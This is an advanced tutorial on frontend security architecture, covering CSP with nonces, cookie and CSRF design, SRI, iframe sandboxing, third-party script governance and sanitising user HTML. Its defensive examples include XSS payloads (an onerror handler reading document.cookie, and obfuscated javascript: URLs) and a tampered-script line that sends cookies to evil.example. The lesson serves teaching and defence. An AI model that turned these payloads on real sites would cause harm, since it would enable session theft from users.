---
summary: Frontend security architecture is the set of design decisions that decide whether one bug becomes a breach. You will learn how rendering, cookie and token choices create or remove XSS and CSRF, how headers, Subresource Integrity and iframes contain damage, how to govern third-party scripts, and how to show user-supplied HTML safely.
difficulty: advanced
minutes: 70
objectives:
  - Explain why XSS and CSRF are consequences of architecture choices, and choose rendering and session designs that remove them
  - Design a strict Content Security Policy with nonces, plus the supporting security headers, and roll it out safely
  - Use Subresource Integrity, iframe sandboxing and checked postMessage to isolate code you do not control
  - Compare ways of loading third-party scripts and argue for a governance process around them
  - Design a pipeline that renders untrusted HTML, Markdown and embeds without executing attacker code
---

## Introduction

Most frontend security incidents do not start with an exotic exploit. They start with an ordinary product decision: a comment box that renders Markdown, a marketing tag added through a tag manager, a session token kept in `localStorage` because it was convenient, a support widget loaded from a vendor's CDN. Each of those decisions is reasonable on its own. Together they decide what happens on the day somebody finds one injection bug: whether the attacker gets a harmless `alert`, or every customer's session.

**Frontend security architecture** is the practice of making those decisions deliberately. Instead of treating security as a list of bugs to fix one by one, you design the application so that whole classes of bugs are impossible or contained: templates that escape by default, cookies the browser will not attach to forged requests, a **Content Security Policy (CSP)** that refuses to run injected scripts, iframes that keep untrusted content in a separate origin, and a process that controls which third-party code runs on your pages at all.

This lesson is a system-design lesson. It assumes you have met the individual attacks and headers, and asks a different question: how do you arrange a large application so that a junior engineer's mistake, a compromised vendor or a malicious comment cannot take it over? It covers four areas, each of which can be read on its own:

1. [XSS and CSRF as design choices](#b6-xss-csrf-design)
2. [Headers, Subresource Integrity and iframe isolation](#b6-security-headers-sd)
3. [Third-party scripts and the supply chain](#b6-third-party-scripts)
4. [Untrusted HTML, Markdown and embeds](#b6-untrusted-html)

## Before you start

- **XSS** — what reflected, stored and DOM-based cross-site scripting are. See [[b3-xss]] and [[b3-xss-prevention]].
- **CSRF** — how a forged cross-site request rides on the victim's cookies. See [[b3-csrf]].
- **Cookies** — `HttpOnly`, `Secure` and `SameSite`. See [[b3-cookie-security-model]] and [[b3-cookie-samesite]].
- **CSP basics** — directives and how a browser enforces them. See [[b3-csp]] and [[b3-csp-nonces-hashes]].
- **Same-origin policy and CORS** — what an origin is and what cross-origin code can read. See [[b3-cors]] and [[b3-browser-security]].
- **Authentication in an SPA** — where sessions live and how they refresh. See [[b6-authentication]].

## The intuition

Think of a ship built with **watertight compartments**. Shipbuilders do not assume the hull will never be breached; they assume it will, and divide the ship so that one breach floods one compartment instead of sinking the vessel. Frontend security works the same way, and the term for it is **defence in depth**: several independent layers, each of which stops the attack on its own if the others fail.

For a script-injection bug the layers look like this. Safe rendering defaults stop most injections from happening. If one slips through, a strict CSP stops the injected script from running. If it runs anyway, `HttpOnly` cookies stop it from reading the session, and short-lived, narrowly scoped credentials limit what it can do with the session it is riding. If the vulnerable code is a third-party widget, a sandboxed iframe on another origin stops it from touching your page at all.

The analogy stops working in one place. A ship's compartments are passive; browser defences are only as good as their configuration, and a single permissive setting (`'unsafe-inline'` in a CSP, `allow-same-origin` next to `allow-scripts` in a sandbox) can quietly remove a whole compartment. A large part of security architecture is keeping those settings strict as the app grows.

## The threat model in one page

Before choosing defences, say what you are defending against. A **threat model** names the assets, the attackers and the paths between them. For a typical web application:

| Asset | Who wants it | Typical frontend path to it |
|---|---|---|
| Session (cookie or token) | Account takeover | XSS reads a token from storage, or acts with the cookie |
| Actions in the user's name | Fraud, spam | CSRF, or XSS calling your API directly |
| Personal data shown on screen | Data theft | XSS or a malicious third-party script reading the DOM |
| Keystrokes on login and payment forms | Credential and card theft | Compromised third-party script ("formjacking", also called Magecart) |
| Your page's appearance | Phishing | Clickjacking (your page framed under a fake one) |

Two observations shape the rest of the lesson. First, **any script running in your origin has your user's full power**: it can read the DOM, call your API with the user's cookies, and change what the user sees. XSS and a malicious third-party script are therefore the same problem from the browser's point of view. Second, the browser enforces boundaries only between **origins** (scheme, host, port). Everything inside one origin trusts everything else inside it. Most of the architecture below is about keeping untrusted code *out* of your origin, or moving it into a different one.

## XSS and CSRF as design choices {#b6-xss-csrf-design}

**Cross-Site Scripting (XSS)** is any situation where attacker-controlled data ends up being executed as code in your page. **Cross-Site Request Forgery (CSRF)** is any situation where another site makes the victim's browser send a request to your server that your server cannot tell apart from a real one. Both are usually taught as bugs. In a large application they are better understood as consequences of design decisions, because a small number of decisions determines whether those bugs can exist at all.

### XSS comes from mixing code and data

Every XSS bug has the same shape: a string from an untrusted source is placed into a context where the browser parses it as markup or code. The classic example is building HTML with string concatenation:

```js title="escaping.js"
function escapeHtml(s) {
  return s
    .replaceAll('&', '&amp;')
    .replaceAll('<', '&lt;')
    .replaceAll('>', '&gt;')
    .replaceAll('"', '&quot;')
    .replaceAll("'", '&#39;');
}

const name = '<img src=x onerror="alert(document.cookie)">';
console.log('unsafe:', `<p>Hello ${name}</p>`);
console.log('safe:  ', `<p>Hello ${escapeHtml(name)}</p>`);
```

```output
unsafe: <p>Hello <img src=x onerror="alert(document.cookie)"></p>
safe:   <p>Hello &lt;img src=x onerror=&quot;alert(document.cookie)&quot;&gt;</p>
```

The unsafe string, assigned to `innerHTML`, creates a real `<img>` element whose `onerror` handler runs. The escaped string renders the literal characters. Note that `&` is replaced first; otherwise the `&` introduced by later replacements would be escaped twice.

The design lesson is not "remember to call `escapeHtml`". In a codebase with hundreds of engineers somebody will forget. The design lesson is to **choose a rendering model where escaping is the default and raw HTML is an explicit, rare, reviewable act**. React, Vue, Angular, Svelte and Lit all escape interpolated text automatically; React makes the exception deliberately ugly (`dangerouslySetInnerHTML={{ __html: ... }}`) so it stands out in review. An architecture built on such a framework turns XSS from "every template is a risk" into "these twelve call sites are a risk", and twelve call sites can be audited, linted and wrapped.

Escaping is also **context-dependent**. HTML escaping protects text between tags and inside quoted attributes. It does not protect a URL in `href` (`javascript:` URLs contain no special HTML characters), a value inserted into a `<script>` block, an inline event handler, or CSS. Frameworks cover the text and attribute cases; the remaining *sinks* — the APIs that turn strings into code — are where XSS survives in modern apps:

| Sink | Why it is dangerous | Safer design |
|---|---|---|
| `innerHTML`, `outerHTML`, `insertAdjacentHTML`, `dangerouslySetInnerHTML` | Parses markup, runs event handlers | Render text nodes; sanitise when HTML is required |
| `href`/`src` with user URLs | `javascript:` URLs run on click | Allowlist URL schemes (see [Untrusted HTML](#b6-untrusted-html)) |
| `eval`, `new Function`, `setTimeout(string)` | Executes strings as code | Never pass data; forbid with CSP |
| `document.write` | Parses markup during load | Do not use |
| Server-side template injecting JSON into `<script>` | `</script>` in data ends the block | Escape `<` as `<`, or put data in a `type="application/json"` element |

A structural defence that turns this list into a browser-enforced rule is **Trusted Types**: with the CSP directive `require-trusted-types-for 'script'`, the browser refuses plain strings at DOM XSS sinks such as `innerHTML` and accepts only objects produced by a named policy you control. Every place that creates HTML must then go through one reviewed policy (typically wrapping a sanitiser). Trusted Types are supported in Chromium-based browsers; check current support for others and treat it as an additional layer, not the only one.

### Where the session lives decides what XSS can steal

Once an attacker can run script, the next question is what that script can reach. The biggest lever is where you keep the session credential.

A token in `localStorage` or `sessionStorage`, or in a JavaScript variable, can be read by any script in the origin and sent to the attacker's server, where it keeps working from anywhere until it expires. A session cookie marked **`HttpOnly`** cannot be read by JavaScript at all. The injected script can still *use* the session while the page is open, by calling your API (the browser attaches the cookie), so `HttpOnly` does not make XSS harmless. It changes the attack from "steal a reusable credential" to "act within the victim's open tab", which is noisier, shorter-lived and easier to detect.

This is why many architectures that need a token for API calls use the **Backend-for-Frontend (BFF)** pattern: the browser holds only an `HttpOnly`, `Secure`, `SameSite` cookie for the BFF, and the BFF holds the OAuth access and refresh tokens server-side and attaches them to upstream calls. If tokens must live in the browser, keep the access token in memory only, make it short-lived, and keep the refresh token in an `HttpOnly` cookie scoped to the refresh endpoint. [[b6-auth-refresh]] covers the refresh flow.

### CSRF comes from ambient credentials

CSRF exists because cookies are **ambient**: the browser attaches them to requests to your site no matter which site started the request. An attacker's page can submit a hidden form to `https://bank.example/transfer`, and before modern defaults the browser would send the user's session cookie with it. The server sees a valid session and performs the transfer.

The design choice is therefore whether your authentication is ambient at all:

- **Bearer tokens in an `Authorization` header** are not ambient. A cross-site page cannot make the browser add your header, and cannot read the token, so classic CSRF does not apply. You traded CSRF risk for XSS exposure of the token, as described above.
- **Cookies** are ambient, so you need CSRF defences. The modern baseline has three layers.

The first layer is the **`SameSite`** cookie attribute. `SameSite=Lax` stops the cookie from being sent on cross-site subrequests and cross-site `POST` form submissions, while still sending it on top-level `GET` navigations (so a link from an email still lands the user logged in). `SameSite=Strict` stops it on all cross-site requests, including navigations. Chromium-based browsers treat a cookie with no `SameSite` attribute as `Lax`, but other browsers have not all adopted that default, so set the attribute explicitly. Note that "site" means registrable domain: `evil.example.com` and `app.example.com` are the same site, so a takeover of any subdomain bypasses `SameSite`.

The second layer is **not changing state on `GET`**. `Lax` deliberately allows top-level `GET` navigations; if `GET /account/delete` deletes the account, `Lax` does not save you.

The third layer is an explicit check that the request came from your own frontend: a **CSRF token** (a random value the server issued, which a cross-site page cannot read, echoed in a header or form field), or verifying the `Origin` header or the `Sec-Fetch-Site` request header (which browsers set to `same-origin`, `same-site`, `cross-site` or `none` and which page script cannot forge). Requiring a custom header such as `X-Requested-With` also works for `fetch` APIs, because a cross-site page cannot send custom headers without passing a CORS preflight that your server rejects. [[b3-csrf-tokens]] and [[b3-csrf-double-submit]] cover the token patterns.

```mermaid title="Which defences apply to which session design"
flowchart TD
  A{"Where is the credential?"} -->|"HttpOnly cookie"| B["Ambient: CSRF possible"]
  A -->|"Token in JS memory or storage"| C["Not ambient: no classic CSRF"]
  B --> D["SameSite=Lax or Strict"]
  B --> E["No state change on GET"]
  B --> F["CSRF token or Origin / Sec-Fetch-Site check"]
  C --> G["XSS can read the token"]
  G --> H["Memory only, short TTL, strict CSP"]
```

### Making the safe path the easy path

In a large codebase the practical architecture is a set of guard rails rather than a set of rules people must remember:

- One rendering framework that escapes by default, with raw-HTML APIs wrapped in a single `SafeHtml` component that always sanitises.
- A lint rule (for example `react/no-danger` or a custom ESLint rule) that flags any new raw-HTML sink so it gets security review.
- A single API client that adds the CSRF header and never sends credentials to third-party origins (see [[b6-api-layer]]).
- Server-set cookies with `HttpOnly; Secure; SameSite=Lax` (or `Strict`) as the platform default, and the `__Host-` cookie name prefix, which makes the browser reject the cookie unless it is `Secure`, has `Path=/` and has no `Domain` attribute, so a sibling subdomain cannot overwrite it.
- A strict CSP as the backstop, covered next.

> [!INTERVIEW] "Is our app safe from XSS because we use React?"
> A good answer says React removes the most common class (unescaped text in templates) but not `dangerouslySetInnerHTML`, user-controlled `href` values with `javascript:` URLs, server-rendered JSON in script tags, direct DOM access through refs, or vulnerabilities in third-party scripts. Then name the layers that catch what slips through: sanitisation, CSP, `HttpOnly` cookies.

## Headers, SRI and iframe isolation {#b6-security-headers-sd}

**Security headers** are HTTP response headers that tell the browser to enforce extra restrictions on a page: which scripts may run, whether the page may be framed, whether HTTPS is mandatory, what other sites may learn from it. **Subresource Integrity (SRI)** lets a page insist that a script or stylesheet fetched from elsewhere is byte-for-byte the file you expected. **iframe isolation** puts code you do not trust into a separate browsing context, ideally on a separate origin, so the browser's own origin boundary protects you. Together they are the containment layer: they assume something got past your code and limit what it can do.

### A strict Content Security Policy

CSP is the most important of these headers, and also the one most often configured so loosely that it does nothing. An **allowlist CSP** such as `script-src 'self' https://cdn.example.com https://www.googletagmanager.com` looks strict, but research by Google found that most real allowlist policies were bypassable: an allowed host that serves JSONP endpoints, old library versions or user uploads lets an attacker load arbitrary script from an "allowed" place.

The design recommended instead is a **strict CSP** based on nonces. A **nonce** is a random value generated fresh for every response; only `<script>` tags carrying that value may run. Injected markup cannot know the nonce, so injected scripts do not run. Here is a policy builder of the kind a server or edge function uses:

```js title="csp.js"
const { randomBytes } = require('node:crypto');

function buildCsp(nonce) {
  const directives = {
    'default-src': ["'self'"],
    'script-src': [`'nonce-${nonce}'`, "'strict-dynamic'"],
    'object-src': ["'none'"],
    'base-uri': ["'none'"],
    'frame-ancestors': ["'none'"],
    'connect-src': ["'self'", 'https://api.example.com'],
  };
  return Object.entries(directives)
    .map(([name, values]) => `${name} ${values.join(' ')}`)
    .join('; ');
}

const nonce = randomBytes(16).toString('base64');
console.log(nonce.length, 'chars of nonce');
console.log(buildCsp('R4nd0mN0nce=='));
```

```output
24 chars of nonce
default-src 'self'; script-src 'nonce-R4nd0mN0nce==' 'strict-dynamic'; object-src 'none'; base-uri 'none'; frame-ancestors 'none'; connect-src 'self' https://api.example.com
```

Sixteen random bytes give a 24-character base64 nonce; the example prints a fixed nonce in the policy so the output is readable. Each directive has a job. `script-src 'nonce-...'` allows only tagged scripts and, as a side effect, blocks inline event handlers (`onclick="..."`) and `javascript:` URLs, which are the payloads of most injections. **`'strict-dynamic'`** says that a script you trusted with a nonce may load further scripts, so a bundler's code-split chunks or a tag loader work without listing their hosts; browsers that support it ignore host allowlists and `'self'` in `script-src`. `object-src 'none'` disables plugins. `base-uri 'none'` stops an injected `<base href>` from redirecting your relative script URLs to the attacker's host. `frame-ancestors 'none'` forbids other sites from framing the page, which defeats **clickjacking** and replaces the older `X-Frame-Options: DENY`. `connect-src` limits where `fetch`, XHR and WebSockets may send data, which makes exfiltration harder (not impossible: navigations and image loads can still leak data, so it is a speed bump, not a wall).

The architectural consequence of a nonce CSP is that **HTML must be generated per response**, because the nonce must change every time. A fully static SPA served from a CDN cannot inject a fresh nonce without an edge function. The alternative for static pages is **hash-based CSP**: list the SHA-256 hash of each allowed inline script (`'sha256-...'`), which works for content that does not change between requests. Either way, inline scripts in your templates must carry the nonce, and frameworks such as Next.js can propagate a nonce from middleware to the scripts they emit.

Rolling a CSP out to a large existing app is its own project. Ship it first as `Content-Security-Policy-Report-Only`, which reports violations without blocking, collect the reports (via the `report-to` directive and a `Reporting-Endpoints` header, or the older `report-uri`), fix or explicitly allow the legitimate violations, then switch to enforcement. Keep the report endpoint after enforcement: a sudden spike of violations is often the first sign of an injection attempt or a vendor script that changed. [[b3-csp-deployment]] covers the mechanics.

### The supporting headers

| Header | What it enforces | Typical value |
|---|---|---|
| `Strict-Transport-Security` (HSTS) | Browser uses HTTPS only for this host, even if a link says `http://` | `max-age=63072000; includeSubDomains; preload` |
| `X-Content-Type-Options` | No MIME sniffing, so an uploaded "image" cannot be run as script | `nosniff` |
| `Referrer-Policy` | How much of the URL is sent to other sites in `Referer` | `strict-origin-when-cross-origin` |
| `Permissions-Policy` | Which powerful features (camera, geolocation, payment) the page and its frames may use | `camera=(), geolocation=(self)` |
| `Cross-Origin-Opener-Policy` (COOP) | Cuts the `window.opener` link to cross-origin popups, isolating your window | `same-origin` |
| `Cross-Origin-Resource-Policy` (CORP) | Which origins may embed your resources | `same-origin` or `same-site` |

`Referrer-Policy` matters more than it looks: password-reset tokens and search queries often sit in URLs, and the default policy in modern browsers (`strict-origin-when-cross-origin`) already trims cross-origin referrers to the origin; set it explicitly so you do not depend on defaults. COOP, together with `Cross-Origin-Embedder-Policy`, also makes a page **cross-origin isolated**, which is required for `SharedArrayBuffer`; that is a performance feature with a security motivation (Spectre-style side channels). [[b3-security-headers]] covers each header in detail. Architecturally, set these headers in **one place** — the CDN, edge function or reverse proxy — so every route gets them, rather than in individual application handlers where a new route can forget.

### Subresource Integrity

When you load a script from a CDN you do not control, you are trusting whoever controls that CDN to keep serving the same file. **SRI** removes that trust: you put the expected hash of the file in the tag, and the browser refuses to execute a response whose hash does not match.

```js title="sri.js"
const { createHash } = require('node:crypto');

function sriFor(content) {
  const digest = createHash('sha384').update(content, 'utf8').digest('base64');
  return `sha384-${digest}`;
}

const original = 'console.log("widget v1");\n';
const tampered = 'console.log("widget v1");fetch("//evil.example/?c="+document.cookie)\n';
console.log(sriFor(original));
console.log(sriFor(tampered));
console.log('match?', sriFor(original) === sriFor(tampered));
```

```output
sha384-ONIaDNVzggFJ2DQqUef5i/5oH3mMhbewX5B8yWSi/o5JxOC23p/vkS8K9RFMPMXm
sha384-affMUH82bvhXoBRg4pkAwpcEszyU4ZSmfJDAKds8P5wc0qH9zxIm5pMICkHA/sAV
match? false
```

The value goes into the tag as `integrity="sha384-ONIa..."` together with `crossorigin="anonymous"`. The `crossorigin` attribute is required for cross-origin files because the browser must fetch the file in CORS mode to be allowed to check its bytes; the CDN must answer with `Access-Control-Allow-Origin`. Build tools can add integrity attributes to your own bundles automatically.

SRI has a hard limit that drives the third-party discussion below: it only works for files that **do not change**. A vendor script served at a stable URL and updated by the vendor whenever they like (`https://vendor.example/widget.js`) cannot have an integrity hash, because the hash would break on their next deploy. SRI fits pinned, versioned files (`library@3.7.1/dist/library.min.js`); for "evergreen" vendor scripts you need isolation instead.

### iframe isolation

The strongest boundary the browser offers is the **origin**. Code in an iframe on a different origin cannot read your DOM, your cookies or your storage, and can talk to you only through `postMessage`. That makes iframes the standard way to embed things you do not trust or do not want to trust: payment fields (card-number inputs hosted on the payment provider's origin, so card data never touches your page), third-party widgets, user-generated HTML and previews of user code.

The `sandbox` attribute adds restrictions on top. An iframe with an empty `sandbox` attribute gets a unique opaque origin and cannot run scripts, submit forms, open popups or navigate the top page. You then grant back only what is needed with tokens such as `allow-scripts`, `allow-forms` and `allow-popups`. One combination needs care: **`allow-scripts` together with `allow-same-origin` on content from your own origin lets the framed script remove its own sandbox**, because it can reach into the parent (same origin) and rewrite the iframe. Put untrusted content on a separate origin — many companies use a dedicated domain such as `usercontent.example` for exactly this — and then the combination is safe.

The other half of iframe isolation is the message channel. `postMessage` crosses the origin boundary, so the receiver must check who sent the message and what it contains:

```js title="message-check.js"
const TRUSTED = new Set(['https://pay.example.com']);

function handleMessage(event, frameWindow) {
  if (!TRUSTED.has(event.origin)) return 'ignored: untrusted origin';
  if (event.source !== frameWindow) return 'ignored: not our iframe';
  const data = event.data;
  if (typeof data !== 'object' || data === null || data.type !== 'payment-result') {
    return 'ignored: unexpected shape';
  }
  return `accepted: status=${String(data.status)}`;
}

const payFrame = {};
console.log(handleMessage({ origin: 'https://evil.example', source: payFrame,
  data: { type: 'payment-result', status: 'ok' } }, payFrame));
console.log(handleMessage({ origin: 'https://pay.example.com', source: {},
  data: { type: 'payment-result', status: 'ok' } }, payFrame));
console.log(handleMessage({ origin: 'https://pay.example.com', source: payFrame,
  data: '<b>ok</b>' }, payFrame));
console.log(handleMessage({ origin: 'https://pay.example.com', source: payFrame,
  data: { type: 'payment-result', status: 'ok' } }, payFrame));
```

```output
ignored: untrusted origin
ignored: not our iframe
ignored: unexpected shape
accepted: status=ok
```

The handler is written as a plain function so it runs in Node; in a page it would be called from `window.addEventListener('message', (e) => handleMessage(e, iframe.contentWindow))`. It checks the exact origin (never `indexOf` or `endsWith`, which `https://pay.example.com.evil.example` defeats), checks that the message came from the specific frame you created, and validates the shape before using any field. When *sending*, always pass an explicit target origin, as in `frame.contentWindow.postMessage(msg, 'https://pay.example.com')`, never `'*'`, or a frame that has navigated to another site will receive your data. [[b3-iframe-sandbox]] and [[b3-postmessage-origin-check]] cover the APIs.

## Third-party scripts and supply chain {#b6-third-party-scripts}

A **third-party script** is JavaScript written and served by someone other than your team: analytics, A/B testing, ads, chat widgets, tag managers, payment SDKs, error reporters. **Supply-chain risk** is the broader idea that the code you ship includes code from many people you have never met — vendor scripts at runtime and npm packages at build time — and that compromising any one of them compromises you. This section treats both as an architecture problem: what you load, how you load it, and who is allowed to decide.

### Why a script tag is a full delegation of trust

A plain `<script src="https://vendor.example/widget.js">` in your page runs with exactly the same power as your own code. It can read every form field, including passwords and card numbers as they are typed; call your API with the user's cookies; rewrite the page; and load further scripts from anywhere your CSP allows. The vendor's security becomes your security, and so does the security of their CDN, their build pipeline and every package they depend on.

This is not hypothetical. "Magecart" attacks in 2018 and later injected card skimmers into checkout pages through compromised third-party scripts. In June 2024 the `polyfill.io` domain, which hundreds of thousands of sites loaded a polyfill script from, came under new ownership and began serving modified code that redirected some mobile visitors to malicious sites. Every site that loaded the evergreen URL ran the new code automatically. Sites that self-hosted a pinned copy were unaffected.

### Loading strategies, from most to least trust

| Strategy | Isolation | Performance cost | Fits |
|---|---|---|---|
| Direct `<script>` from vendor URL | None; full page access | Blocks or competes with your code | Rarely justified |
| Self-hosted, pinned copy with SRI | Code fixed and reviewed, but still full access | You control caching | Libraries, SDKs you can version |
| Loaded through a tag manager | None, and anyone with tag-manager access can add scripts | Often heavy | Marketing tags, with governance |
| Cross-origin iframe | Origin boundary; talks through `postMessage` | Extra document | Widgets, payment fields, ads |
| Web Worker or off-main-thread (for example Partytown) | Off the main thread; DOM access proxied | Reduces main-thread work | Analytics; not a security boundary by itself |
| Server-side (call the vendor from your backend) | Vendor code never runs in the browser | None in browser | Analytics events, conversions APIs |

The table encodes the main design principle: **move code down the list as far as its job allows**. An analytics vendor that only needs events can often receive them from your server or through a first-party endpoint. A chat widget that needs UI can live in an iframe. A payment form should use the provider's hosted fields in their iframes, which also keeps your pages out of most of the scope of card-industry compliance. Only code that truly must touch your DOM should run in your origin, and then preferably pinned and self-hosted.

Note that moving a script to a Web Worker helps performance but does not by itself contain it: tools that proxy DOM access from a worker still give the script access to the document through the proxy.

### Governance: who may add a script

Tag managers exist so that marketing teams can add scripts without an engineering release. From a security perspective that is a second, unreviewed deployment pipeline into your production pages. The architecture that keeps the benefit and limits the risk is a governance process:

- **An inventory** of every third-party script, its owner inside the company, its purpose, the data it can see and the pages it runs on. If nobody owns a tag, remove it.
- **Page scoping.** Do not load marketing tags on login, password reset, account settings or checkout pages. Those pages carry the highest-value inputs and need the least tracking.
- **CSP as enforcement.** A strict CSP with `'strict-dynamic'` allows scripts loaded by trusted scripts, so a tag manager can still load new tags; tighten `connect-src` and use CSP reports to see what each vendor actually contacts. On sensitive pages, use a stricter policy without the tag manager at all.
- **Change monitoring.** For scripts you cannot pin, monitor what is served (hash the response periodically, alert on change) and watch CSP violation reports for new destinations. Card-industry rules (PCI DSS 4.0) now require an inventory, authorisation and integrity checks for scripts on payment pages, for exactly these reasons.
- **Performance budgets.** Every vendor script also costs load time; count them against [[b6-perf-budgets]] so they compete for space like your own code does.

### The build-time supply chain

The same reasoning applies to npm dependencies, which end up inside your own bundle with no boundary at all. A malicious version of a popular package, a typo-squatted name, or a compromised maintainer account can put attacker code into your production build. The defences are mostly about making changes deliberate:

- Commit the **lockfile** and install with `npm ci` in CI so builds use exactly the reviewed versions, not whatever is newest.
- Review dependency updates as code changes (tools such as Dependabot or Renovate open them as pull requests) and prefer fewer, well-maintained dependencies; each one is a maintainer you are trusting.
- Run `npm audit` or an equivalent scanner for known vulnerabilities, and consider disabling install scripts (`npm ci --ignore-scripts`) where your dependencies do not need them, because `postinstall` scripts run arbitrary code on developer machines and CI.
- Keep secrets out of the frontend bundle entirely. Anything in client JavaScript is public, so a supply-chain compromise of the bundle cannot leak a secret that was never there.

> [!WARNING] Evergreen URLs and SRI do not mix
> A vendor URL without a version (`/widget.js`, `/latest/sdk.js`) can change at any moment, so it cannot carry an integrity hash. If you must load one, treat it as untrusted: isolate it in an iframe or restrict it with page scoping and CSP, and monitor it. Do not add `integrity` and hope the vendor never deploys.

## Untrusted HTML, Markdown and embeds {#b6-untrusted-html}

Many products must show content written by users or by other systems: comments with formatting, wiki pages, support tickets, emails in a webmail client, rich-text descriptions from a CMS, link previews and video embeds. This content is **untrusted**: assume any of it may have been written by an attacker. The goal is to show its formatting without ever letting it run script or impersonate your interface. This section describes a pipeline for doing that.

### Prefer a format that cannot carry script

The safest untrusted HTML is none at all. If users need bold, links and lists, store a **structured format** — Markdown text, or a JSON document tree from a rich-text editor (ProseMirror, Lexical, Slate and Tiptap all have one) — and render it with your framework's components, which escape text by default. Rendering a JSON tree such as `{ type: 'link', href, children }` with React components means there is no HTML parser involved at all, so there is nothing for `<script>` or `onerror` to hide in. The only attribute that needs care is the URL.

Markdown is less safe than it looks, because the CommonMark specification allows raw HTML inside Markdown. Configure the renderer to drop raw HTML (for example `html: false` in markdown-it, or rendering with `react-markdown`, which ignores raw HTML unless you add a plugin), and still sanitise its output if any HTML reaches the DOM.

### Validate URLs by scheme

Links and images are the attribute-level hole that escaping does not close. `javascript:alert(1)` contains no characters that HTML escaping touches, yet clicking a link with that `href` runs the code. The fix is to parse the URL and allow only known-safe schemes:

```js title="safe-href.js"
const SAFE_SCHEMES = new Set(['http:', 'https:', 'mailto:']);

function safeHref(raw, base = 'https://app.example.com/') {
  let url;
  try {
    url = new URL(raw, base);
  } catch {
    return null;
  }
  return SAFE_SCHEMES.has(url.protocol) ? url.href : null;
}

for (const input of [
  'https://docs.example.com/guide',
  '/settings',
  'javascript:alert(1)',
  ' JaVaScRiPt:alert(1)',
  'java\tscript:alert(1)',
  'data:text/html,<script>alert(1)</script>',
  'mailto:help@example.com',
]) {
  console.log(JSON.stringify(input).padEnd(46), '->', safeHref(input));
}
```

```output
"https://docs.example.com/guide"               -> https://docs.example.com/guide
"/settings"                                    -> https://app.example.com/settings
"javascript:alert(1)"                          -> null
" JaVaScRiPt:alert(1)"                         -> null
"java\tscript:alert(1)"                        -> null
"data:text/html,<script>alert(1)</script>"     -> null
"mailto:help@example.com"                      -> mailto:help@example.com
```

The important design choice is to use the platform's **URL parser** rather than a regular expression. `new URL` follows the same WHATWG URL standard the browser uses when it follows the link, so it strips the leading space and the embedded tab and lower-cases the scheme exactly as the browser would. A hand-written check such as `raw.startsWith('javascript:')` misses the last three dangerous inputs. The check is also an **allowlist**: unknown schemes are rejected, so a new dangerous scheme does not slip through. Relative URLs resolve against the app's own origin and are allowed.

### Sanitise HTML you cannot avoid

Sometimes the content really is HTML: emails, CMS output, imported documents. Then you need a **sanitiser**, a library that parses the HTML and removes everything not on an allowlist of elements and attributes. DOMPurify is the widely used choice in browsers; it parses with the browser's own parser (so it sees the markup the way the browser will), drops scripts, event-handler attributes, dangerous URLs and other known tricks, and returns safe markup.

Three rules make sanitisation reliable. **Sanitise as close to rendering as possible**, on the client, with a library that uses the same parser that will render the result; sanitising on the server with a different parser and then inserting the result on the client is the setup for **mutation XSS**, where markup that looked safe to one parser is re-parsed into something dangerous by another. **Never modify the HTML after sanitising**, for example by string-replacing or concatenating, for the same reason. And **configure the allowlist narrowly** for the use case: a comment needs `p`, `a`, `strong`, `em`, `ul`, `li` and `code`, not `form`, `style` or `iframe`.

Sanitisation also only addresses script execution. Allowed HTML can still harm the product: CSS that overlays a fake login box, a link whose text says one domain and whose `href` points to another, or a huge image that tracks who opened it. Decide on those separately (strip `style` attributes, show link destinations, proxy remote images). Browsers are also standardising a built-in **HTML Sanitizer API** (`Element.setHTML()`); at the time of writing it is not available in every browser, so treat it as a future replacement for a library, not a dependency.

### Isolate what you cannot sanitise

Some content cannot be made safe by filtering because running it is the point: a user's HTML/JS playground, an uploaded HTML report, a full email with complex styling. For those, use **origin isolation**: serve the content from a separate origin (`usercontent.example`, not a subdomain of your app if you rely on `SameSite` or cookie scoping) inside a sandboxed iframe, with its own restrictive CSP. Whatever the content does, it runs in an origin that holds no session, no data and no access to your DOM. Serve uploaded files with `Content-Disposition: attachment` or from the isolated origin, and with `X-Content-Type-Options: nosniff`, so an upload cannot be loaded as a script or rendered as HTML in your origin.

### Embeds

Embeds (video players, social posts, maps) are third-party iframes chosen by your users. Do not accept arbitrary embed HTML. Instead, accept a URL, match it against an allowlist of providers (for example, only `https://www.youtube.com/watch?v=...`), extract the id, and render your own iframe with a known `src`, a `sandbox` with only the needed tokens, `allow` limited to features the player needs, `referrerpolicy` and `loading="lazy"`. **oEmbed** responses, which return provider-generated HTML, should be treated as untrusted HTML too: use them for metadata (title, thumbnail) and build the iframe yourself.

```mermaid title="A pipeline for user content"
flowchart LR
  A["User input"] --> B{"Format?"}
  B -->|"Rich text JSON or Markdown"| C["Render with components, raw HTML off"]
  B -->|"HTML required"| D["Sanitise on client with allowlist"]
  B -->|"Must run code"| E["Sandboxed iframe on separate origin"]
  B -->|"Embed URL"| F["Provider allowlist, build own iframe"]
  C --> G["safeHref on every link and image"]
  D --> G
```

## In real systems

Large products combine all four areas. Google's published guidance and its own products use nonce-based strict CSP and Trusted Types across many applications, and serve user content from separate sandbox domains (`googleusercontent.com`). GitHub renders user Markdown through a sanitising pipeline and serves raw user files from a separate domain. Payment providers such as Stripe and Adyen supply card fields as cross-origin iframes so merchants never handle card numbers. Webmail clients render email bodies in sandboxed iframes with remote images proxied, because email HTML is attacker-controlled by definition.

A pattern common to all of them is **centralisation**: one place sets headers (the edge), one component renders user HTML, one module validates URLs, one team owns the third-party inventory. Security that depends on every feature team getting details right does not survive growth; security built into shared infrastructure does.

## Trade-offs and alternatives

| Decision | Benefit | Cost |
|---|---|---|
| `HttpOnly` cookie session (with BFF) | XSS cannot steal a reusable credential | Needs CSRF defences and a server component |
| Bearer token in memory | No CSRF, simple cross-domain APIs | Any XSS can use or read it; refresh flow complexity |
| Nonce-based strict CSP | Blocks most injected scripts even when an XSS bug exists | Requires per-response HTML; rollout effort; vendor scripts must be compatible |
| Trusted Types | Makes DOM XSS sinks a compile-time-like rule | Browser support varies; refactor of HTML-producing code |
| Cross-origin iframes for third parties | Strong isolation | Extra documents, layout and communication complexity |
| Separate user-content origin | Contains anything user content does | Extra domain, certificates, deployment |

The most common tension is **product speed versus control of third-party code**. Removing the tag manager entirely is rarely realistic; scoping it away from sensitive pages and governing it usually is. The second is **static hosting versus nonces**: if HTML must be static, use hash-based CSP and avoid inline scripts.

## Common mistakes

> [!MISTAKE] Allowlist CSP with `'unsafe-inline'`
> A policy that includes `'unsafe-inline'` in `script-src` (without a nonce or hash, which make browsers ignore it) permits inline handlers and inline scripts, the very payloads of XSS. Policies like this often exist only to pass a scanner. Use nonces or hashes with `'strict-dynamic'`.

